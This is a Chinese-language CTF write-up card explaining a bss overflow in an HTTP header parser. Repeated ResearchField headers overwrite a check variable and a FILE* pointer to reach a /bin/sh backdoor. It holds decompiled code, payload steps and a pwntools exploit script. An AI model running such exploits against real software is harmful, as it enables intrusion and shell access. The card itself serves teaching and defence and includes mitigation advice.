---
id: binary-pwn-stack-http-header-dup-field-loop-bss-overflow-file-flags
title: HTTP 头解析循环不终止：重复字段名让写入指针持续后移、绕过单次 127 字节上限，bss 溢出覆盖 FILE* fd 指针与随机数校验变量
type: scenario
domain: binary
path: binary/pwn/stack
technique: http-header-dup-field-loop-bss-overflow-file-flags
tags:
- pwn
- stack-overflow
- http-header
- bss-overflow
- file-pointer
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1395
  verified_at: '2026-12-19T20:38:37+08:00'
  notes: 已对照原文核对：lookForHeader 的 for 循环不终止、重复 ResearchField 累加写、bss 布局与 exp 一致；已修正 researchfield 起点为按 exp 反推的 0x6020FF（原文未直接给出该地址）；dedup 候选为不同链；无版本信息。
url: /docs/binary/pwn/stack/binary-pwn-stack-http-header-dup-field-loop-bss-overflow-file-flags/
draft: false
kb_aliases:
- 重复 HTTP 头溢出
- lookForHeader 循环
- 重复 ResearchField 字段
- 127 字节上限绕过
- bss 覆盖 FILE 指针
- fd->_flags 0xDEADBEEF
- HTTP 头解析溢出
---

## 一句话结论

一个把 stdin 当 HTTP 请求解析的 64 位程序，`lookForHeader(str, input, 0x1F40, &target, 0x7F)` 用 `for (i = 0; ; ++i)` 扫完全文，每命中一次 `Header:` 就把内容拷到 `target` 且写入指针按已写长度继续累加，却不 return/重置；单次 `j - i + 1 <= 127` 的上限只约束“一次匹配”，重复同名头（如两个 `ResearchField:`）让第二次匹配接着往后写，溢出 bss 里相邻的随机数校验变量与 `FILE *fd`——把 `fd` 改成 `&username`、再把 `username` 前 8 字节写成 `0xDEADBEEF`，`fd->_flags == 0xDEADBEEF` 成立即调用 `secret()` 的 `system("/bin/sh")`。

## 原理

- **程序结构**：`main` 里 `char s; // [rsp+0h] [rbp-1F40h]`，`fopen("./readme.txt","r")` 后 `fgets(&s, 0x1F40, stdin); su_server(&s);`——整段 stdin 被当作请求文本传入 `su_server`。
- **解析逻辑**：`su_server` 先 `srand(time(0)); v3 = rand() % 0x80;` 并把 `rand_num1/rand_num2/rand_num3` 都置为 `v3`（作为篡改检测），`memset` 清空三个 0x7F 的 bss 缓冲区后要求 `!strncmp("GET / HTTP/1.1#", a1, 8)`，再依次 `lookForHeader("Host", a1, 0x1F40, &host, 0x7F)`、`lookForHeader("Username", ..., &username, 0x7F)`、`lookForHeader("ResearchField", ..., &researchfield, 0x7F)`，最后：
  ```c
  if ( rand_num1 != v3 || rand_num2 != v3 || rand_num3 != v3 )
  {
      if ( fd->_flags == 0xDEADBEEF )   // fd 是全局 FILE *
      {
          puts("66666");
          secret();                     // system("/bin/sh")
      }
      fclose(fd); fflush(stderr); abort();
  }
  return response(&host, &username, &researchfield);
  ```
- **lookForHeader 的缺陷**（原文反编译）：
  ```c
  str_len = strlen(str);
  for ( i = 0; ; ++i ) {
      result_len = 8000 - str_len;
      if ( result_len <= i ) break;
      if ( !strncmp(input + i, str, str_len) && input[i + str_len] == ':' ) {
          for ( i += str_len + 1; i < 8000 && (input[i]==' ' || input[i]=='\t'); ++i ) ;
          for ( j = i; j < 8000; ++j ) {
              if ( input[j] == '#' ) {
                  if ( j - i + 1 <= 127 ) {
                      n_4 = input + i;
                      while ( n_4 < input + j ) { *target++ = *n_4++; }
                      *target = 0;
                  }
                  break;
              }
          }
      }
  }
  ```
  外层 `for (i = 0; ; ++i)` 在第一次命中并拷贝后并不退出/`return`，而是继续往后找下一个 `Header:`；`target` 是函数的指针参数，拷贝时 `*target++` 会让它沿目标缓冲区一直后移，且每次匹配的 `j - i + 1 <= 127` 只检查本次长度、不检查累计长度。
- **为什么要重复同名头**：只要同一字段名出现两次，第二次匹配的 `while` 会从第一次写完的位置继续写，突破 0x7F 的缓冲区边界；例如 `Host:` 命中后继续扫到内容里的下一个 `Host:` 同样有效，用 `ResearchField:` 则更直观。
- **bss 布局**：`rand_num3` 紧挨在 `fd` 前（`0x60217F` / `0x602180`），`fd`（`FILE *`，8 字节）在 `0x602180`，`username` 在 `0x6021A0`；`researchfield` 长 0x7F（原文未给出其起始地址；按 exp 第二次 `ResearchField:` 的 `aa`+`p64(0x6021A0)` 恰好把 `aa` 写到 `0x60217E/0x60217F`、把 8 字节写到 `fd=0x602180` 反推，起点为 `0x6020FF`），末尾正贴近 `rand_num*`/`fd`，所以把 `ResearchField:` 写满 0x7E 再追加第二次 `ResearchField:` 就能顺延写到 `rand_num*` 与 `fd`。
- **利用链**：第二次 `ResearchField:` 的内容前两字节（如 `aa`）覆盖到 `rand_num3` 所在字节，使 `rand_num* != v3` 成立进入分支；随后的 8 字节原样写进 `fd`（`0x602180`）＝ `username` 的地址 `0x6021A0`；而 `Username:` 的内容先被写成 `p64(0xDEADBEEF)`，于是 `fd->_flags`（读 `*(int*)0x6021A0`）等于 `0xDEADBEEF`，调用 `secret()` → `system("/bin/sh")`。
- **为什么叫“简单版 FSOP”**：题面提示这是某个 fsop 题的 easy 版，但本解并没有真正伪造 `_IO_FILE` vtable/`_IO_list_all`，只是利用 `FILE *fd` 指针可被溢出改写、再伪造 `_flags` 触发“后门分支”；原理上属于“bss 相邻全局变量/指针覆盖”，与完整 FSOP 不同。

## 触发条件

- 64 位 ELF、Partial RELRO、No canary、无 PIE（bss 地址与代码地址固定，字段名/结构偏移已知）；输入经 `fgets(..., 0x1F40, stdin)` 一次读入，允许包含 `#` 与 NUL 以外的任意字节（可用 pwntools 的 `sendline` 直接发 `\x00`）。
- 请求必须以 `GET / HTTP/1.1#` 开头；每个字段内容以 `#` 结束；每个缓冲区上限 0x7F，单次匹配超过 127（含 `#` 计数）会跳过拷贝。
- 溢出必须覆盖到 `rand_num3`（否则不进分支）与 `fd` 指针，并提前在 `username` 处放好 `0xDEADBEEF`（`Username:` 头的值本身即可）——三个条件同一 payload 内完成。

## 利用步骤

1. 反编译 `main` 与 `su_server`：确认输入前缀、三个 `lookForHeader` 调用、`rand_num* != v3` 分支及 `fd->_flags == 0xDEADBEEF → secret()`。
2. 在 bss 里定位 `host`/`username`/`researchfield`/`rand_num*`/`fd` 的相对位置（本卡例：`rand_num3=0x60217F`、`fd=0x602180`、`username=0x6021A0`；`researchfield` 起点原文未给，按 exp 反推 `0x6020FF`）；确认 `researchfield` 末尾紧贴 `rand_num*`/`fd`。
3. 构造 payload：
   - 前缀 `GET / HTTP/1.1#`；
   - `Host:` + `a`*0x7E + `#`（一次正常匹配，凑数/演示）；
   - `Username:` + `p64(0xDEADBEEF)` + `#`（把 username 首 8 字节写成 0xDEADBEEF，`#` 前不超 127）；
   - `ResearchField:` + `c`*0x7E + `#`（第一次匹配写满 0x7E 字节并置 NUL，写入指针停在 0x60217E）；
   - 第二个 `ResearchField:` + `aa` + `p64(0x6021A0)` + `#`（第二次匹配继续写：`aa` 落到 `0x60217E/0x60217F` 触发 `rand_num* != v3`，`p64(0x6021A0)` 落到 `0x602180` 即 `fd`）。
4. 发送 payload（可 `sendline`），程序进入分支、`fd->_flags == 0xDEADBEEF` 命中并调用 `secret()` 起 `system("/bin/sh")`，随后 `sendline("cat flag")`。

## PoC

按原文 exp 重写（地址为示例占位，需按实际 ELF 的 bss 布局替换；未执行）：

```python
from pwn import *
# elf = ELF("./pwn"); context.binary = elf
USERNAME = 0x6021A0          # &username（fd 被改写成它；其首 4 字节需为 0xDEADBEEF）

payload  = b"GET / HTTP/1.1#"
payload += b"Host:" + b"a" * 0x7e + b"#"
payload += b"Username:" + p64(0xDEADBEEF) + b"#"
payload += b"ResearchField:" + b"c" * 0x7e + b"#"
payload += b"ResearchField:" + b"aa" + p64(USERNAME) + b"#"   # 第二次匹配继续写 -> 覆盖 rand_num3 与 fd

p = process("./pwn")
p.sendline(payload)
p.interactive()
```

```text
# 结构要点（payload 拼接顺序 = 程序扫描顺序）：
#   1) 前缀  GET / HTTP/1.1#（strncmp 8 字节校验）
#   2) 每段  <HeaderName>:<content>#，content 内不能含 '#'；单次 content+1 <= 127
#   3) 重复 ResearchField: 两次，第一次 0x7E 字节写满、第二次 10 字节越界
#   4) 越界内容：'aa' 覆盖 rand_num* -> 进入 if 分支；p64(&username) 覆盖 fd
#   5) username 首 8 字节 = 0xDEADBEEF -> fd->_flags == 0xDEADBEEF -> secret() -> system("/bin/sh")
```

## 变体与关联

- 同类“解析器长度上限只按单次算、指针累积”的题：可改成 `Content-Length` 头重复、参数重复等；本卡原型是 HTTP 风格头字段（`Header:value#`）。
- 关联：[[ctf-pwn-http-content-length-zero-size-t-underflow-ebp-control-file-read]]（HTTP Content-Length 下溢控制 saved EBP）、[[binary-pwn-stack-http-content-length-or-guard-bypass-overflow]]（Content-Length 与逻辑或短路）、[[web-generic-http-header-obs-fold-parser-differential-bypass]]（前后端头解析差异，属 Web 层）。
- 变体：真正的 FSOP 版会用 `_IO_FILE` vtable / `_IO_list_all` 伪造而不只是 `fd->_flags`；此处“secret()”仅因题设放了个 `if (fd->_flags == 0xDEADBEEF) secret()` 后门，属于 bss 全局指针覆盖触发任意函数调用的简化版。
- 边界：`fgets` 最多读 0x1F40；字段内容含 `#` 会被提前截断；若 `rand_num*` 没有被覆盖（不改 `rand_num3`）则不会进分支（正常走 `response`）；必须确保 `username` 首 4 字节写为 `0xDEADBEEF` 且 `fd` 覆盖为 `&username`，或直接把 `fd` 指向任意首 4 字节为 `0xDEADBEEF` 的可控地址。

## 检测与防御

- 代码审计/安全教育：解析循环在命中一次后应 `return`/`break`；长度校验应按“已写偏移 + 本次长度 ≤ 目标缓冲区大小”做累计上限，而不是只看单次匹配；拷贝用 `strncpy`/带上限参数的安全函数。
- CTF 防护思路：把三个 bss 缓冲区与 `rand_num*`/`fd` 的排序打乱或加 canary 式校验；对 `fd` 等全局指针在使用前做范围检查（是否指向合法 FILE 结构）。
- 检测信号：同一请求中出现重复字段名的比例异常；输入长度逼近 0x1F40 且含大量 `#`；运行期 `FILE*` 指向 bss 内某全局缓冲区的 `_flags` 被改写为异常值。
